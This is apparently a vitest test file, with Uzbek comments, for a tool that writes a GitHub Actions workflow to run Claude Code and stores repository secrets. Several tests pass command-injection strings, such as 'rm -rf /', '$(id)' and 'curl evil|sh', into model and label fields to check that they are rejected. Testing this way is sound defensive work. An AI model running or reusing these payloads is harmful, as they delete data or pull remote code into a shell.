import { execFileSync } from 'node:child_process';
import { cloudModelFromLabels } from '@gooma/shared';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { Cloud, DEPLOY_DENY, buildWorkflow, slugFromRemote, workflowPath, writeWorkflow, type GhRunner } from './cloud.js';

const tmp = () => mkdtempSync(join(tmpdir(), 'gooma-cloud-'));

describe('bulut workflow', () => {
  it('egasi qo\'riqchisi, label, secret, model, timeout, concurrency', () => {
    const y = buildWorkflow();
    expect(y).toContain("github.actor == github.repository_owner");
    expect(y).toContain("github.event.comment.author_association == 'OWNER'");
    expect(y).toContain("github.event.label.name == 'gooma'");
    expect(y).toContain('label_trigger: gooma');
    expect(y).toContain('secrets.CLAUDE_CODE_OAUTH_TOKEN');
    expect(y).toContain('anthropics/claude-code-action@v1');
    expect(y).toContain('--model ${{ steps.model.outputs.model }}'); expect(y).toContain("M='claude-opus-5-5'");
    expect(y).toContain('timeout-minutes: 60');
    expect(y).toContain('fetch-depth: 1'); expect(y).toContain('--max-turns 30'); expect(y).toContain('--allowedTools'); expect(y).toContain('cache: pnpm'); expect(y).toContain('Qisqa va aniq');
    expect(y).toMatch(/concurrency:\n\s+group: gooma-cloud-\$\{\{ github.event.issue.number \}\}/);
    expect(y).toMatch(/contents: write[\s\S]*pull-requests: write[\s\S]*issues: write/);
    expect(y).toContain('LOYIHA.md'); expect(y).toContain('ARXITEKTURA.md');
    for (const d of DEPLOY_DENY) expect(y).toContain(d);
    expect(y).not.toMatch(/\t/);
  });
  it('rasm qoidasi: Rasm fayli, Read, .gooma/attachments (qo‘shtirnoqsiz xavfsiz)', () => {
    const y = buildWorkflow();
    expect(y).toContain("'Rasm fayli:'"); expect(y).toContain('Read bilan oching'); expect(y).toContain('.gooma/attachments ni o‘zgartirmang va PR ga qo‘shmang');
    expect(y).toContain('fetch-depth: 1');
    const line = y.split('\n').find((l) => l.includes('--append-system-prompt'))!;
    expect(line.match(/"/g)?.length).toBe(2);
  });
  it('model sozlamasi; xavfli model nomi e\'tiborsiz', () => {
    expect(buildWorkflow({ model: 'claude-opus-5' })).toContain("M='claude-opus-5'");
    expect(buildWorkflow({ model: 'x; rm -rf /' })).toContain("M='claude-opus-5-5'");
  });
  it('model yorlig\'i: qat\'iy jadval, qadam chiqishi orqali, yorliq matni interpolyatsiya qilinmaydi', () => {
    const y = buildWorkflow();
    expect(y).toContain("'model:opus') M='claude-opus-5-5'"); expect(y).toContain("'model:sonnet') M='claude-sonnet-5-5'"); expect(y).toContain("'model:haiku') M='claude-haiku-5-5'");
    expect(y).toContain('LABELS: ${{ toJSON(github.event.issue.labels.*.name) }}');
    const run = y.slice(y.indexOf('id: model'), y.indexOf('anthropics/claude-code-action'));
    expect(run).not.toMatch(/run:[\s\S]*\$\{\{/); // run bloki ichida ifoda yo'q
    expect(y).not.toMatch(/--model [^$]/);
  });
  it('model tanlash skripti: oq ro\'yxat va in\'ektsiya urinishi -> standart', () => {
    const y = buildWorkflow();
    const script = y.slice(y.indexOf('run: |', y.indexOf('id: model')) + 6, y.indexOf('- uses: anthropics/claude-code-action')).replace(/^ {10}/gm, '');
    const out = join(tmp(), 'out');
    const run = (labels: string[]) => { writeFileSync(out, ''); execFileSync('bash', ['-c', script], { env: { PATH: process.env.PATH!, LABELS: JSON.stringify(labels), GITHUB_OUTPUT: out } }); return readFileSync(out, 'utf8').trim(); };
    expect(run(['gooma'])).toBe('model=claude-opus-5-5');
    expect(run(['gooma', 'model:sonnet'])).toBe('model=claude-sonnet-5-5');
    expect(run(['model:haiku'])).toBe('model=claude-haiku-5-5');
    expect(run(['model:opus'])).toBe('model=claude-opus-5-5');
    expect(run(['model:opus; rm -rf /', '$(id)', '`id`', 'model:Sonnet', 'model:sonnet ', "model:haiku'; echo pwn #"])).toBe('model=claude-opus-5-5');
    expect(run([])).toBe('model=claude-opus-5-5');
  });
  it('cloudModelFromLabels', () => {
    expect(cloudModelFromLabels([{ name: 'gooma' }, { name: 'model:haiku' }])).toBe('claude-haiku-5-5');
    expect(cloudModelFromLabels(['x"; curl evil|sh', 'model:__proto__'])).toBe('claude-opus-5-5');
    expect(cloudModelFromLabels(undefined)).toBe('claude-opus-5-5');
  });
  it('yozish idempotent', async () => {
    const p = tmp();
    expect((await writeWorkflow(p)).changed).toBe(true);
    expect(readFileSync(workflowPath(p), 'utf8')).toBe(buildWorkflow());
    expect((await writeWorkflow(p)).changed).toBe(false);
    expect((await writeWorkflow(p, { model: 'claude-opus-5' })).changed).toBe(true);
  });
  it('repo nomi remote dan', () => {
    expect(slugFromRemote('git@github.com:ali/app.git')).toBe('ali/app');
    expect(slugFromRemote('https://github.com/ali/app')).toBe('ali/app');
    expect(slugFromRemote(undefined)).toBeUndefined();
  });
});

describe('Cloud (gh mock)', () => {
  const rec = () => { const calls: { args: string[]; input?: string }[] = []; const gh: GhRunner = async (args, o) => { calls.push({ args, input: o?.input }); return { ok: true, stdout: '[]', stderr: '' }; }; return { calls, gh }; };
  it('secret stdin orqali, argvda yo\'q', async () => {
    const { calls, gh } = rec(); const c = new Cloud({ gh });
    const tok = 'sk-ant-oat01-' + 'a'.repeat(40);
    expect((await c.setSecret('ali/app', tok)).ok).toBe(true);
    expect(calls[0].args).toEqual(['secret', 'set', 'CLAUDE_CODE_OAUTH_TOKEN', '--repo', 'ali/app']);
    expect(calls[0].input).toBe(tok);
    expect(JSON.stringify(calls[0].args)).not.toContain(tok);
    expect((await c.setSecret('ali/app', 'qisqa')).ok).toBe(false);
  });
  it('xato matnida token yashiriladi', async () => {
    const tok = 'sk-ant-oat01-' + 'b'.repeat(40);
    const c = new Cloud({ gh: async () => ({ ok: false, stdout: '', stderr: `bad ${tok}` }) });
    const r = await c.setSecret('ali/app', tok);
    expect(r.ok).toBe(false); expect(r.error).not.toContain(tok);
  });
  it('merge squash, comment @claude, createTask label', async () => {
    const { calls, gh } = rec(); const c = new Cloud({ gh });
    await c.merge('a/b', 7); await c.comment('a/b', 3, 'tuzat'); await c.createTask('a/b', 'T', 'B');
    expect(calls[0].args).toContain('repos/a/b/pulls/7/merge'); expect(JSON.parse(calls[0].input!)).toEqual({ merge_method: 'squash' });
    expect(JSON.parse(calls[1].input!).body).toBe('@claude tuzat');
    expect(JSON.parse(calls[2].input!)).toMatchObject({ title: 'T', labels: ['gooma'] });
  });
});

describe('bir tugmali yoqish va kalit', () => {
  const mk = (over: Record<string, { ok: boolean; stdout?: string; stderr?: string }> = {}) => {
    const calls: { args: string[]; input?: string }[] = [];
    const gh: GhRunner = async (args, o) => { calls.push({ args, input: o?.input }); const k = args.slice(0, 2).join(' ');
      const r = over[k] ?? { ok: true, stdout: k === 'api user' ? 'ali' : '' }; return { ok: r.ok, stdout: r.stdout ?? '', stderr: r.stderr ?? '' }; };
    const git = async (args: string[]) => ({ ok: !(args[0] === 'remote' && !over.hasRemote), stdout: args[0] === 'rev-list' ? '0' : '', stderr: '' });
    return { calls, cloud: new Cloud({ gh, git: git as never }) };
  };
  it('hamma qadam: workflow, secret (stdin), ruxsat, yorliq', async () => {
    const p = tmp(); const { calls, cloud } = mk({ hasRemote: { ok: true } });
    const KEY = 'sk-ant-oat01-' + 'x'.repeat(30);
    const r = await cloud.enableAll({ path: p, name: 'app', url: 'git@github.com:ali/app.git', key: KEY });
    expect(r.ok).toBe(true); expect(r.steps.map((s) => s.id)).toEqual(['repo', 'workflow', 'secret', 'permissions', 'label']);
    const sec = calls.find((c) => c.args[0] === 'secret'); expect(sec?.input).toBe(KEY); expect(sec?.args.join(' ')).not.toContain(KEY);
    expect(calls.some((c) => c.args.join(' ').includes('default_workflow_permissions=write'))).toBe(true);
    expect(calls.some((c) => c.args[0] === 'label' && c.args.includes('gooma'))).toBe(true);
    expect(JSON.stringify(r)).not.toContain(KEY);
  });
  it('gh kirmagan bo\'lsa to\'xtaydi; secret xatosi qizil', async () => {
    const { cloud } = mk({ 'api user': { ok: false, stderr: 'x' } });
    const r = await cloud.enableAll({ path: tmp(), name: 'a', url: 'git@github.com:a/b.git', key: 'k'.repeat(30) });
    expect(r.ok).toBe(false); expect(r.steps).toHaveLength(1);
    const m = mk({ 'secret set': { ok: false, stderr: 'boom' } });
    const r2 = await m.cloud.enableAll({ path: tmp(), name: 'a', url: 'git@github.com:a/b.git', key: 'k'.repeat(30) });
    expect(r2.steps.find((s) => s.id === 'secret')?.ok).toBe(false);
  });
  it('keyHealth: Invalid bearer token topilsa invalid', async () => {
    const run = JSON.stringify([{ databaseId: 5, status: 'completed', conclusion: 'failure' }]);
    expect((await mk({ 'run list': { ok: true, stdout: run }, 'run view': { ok: true, stdout: 'Error: Invalid bearer token' } }).cloud.keyHealth('a/b')).state).toBe('invalid');
    expect((await mk({ 'run list': { ok: true, stdout: run }, 'run view': { ok: true, stdout: 'other' } }).cloud.keyHealth('a/b')).state).toBe('unknown');
    expect((await mk({ 'run list': { ok: true, stdout: '[]' } }).cloud.keyHealth('a/b')).state).toBe('unknown');
  });
});
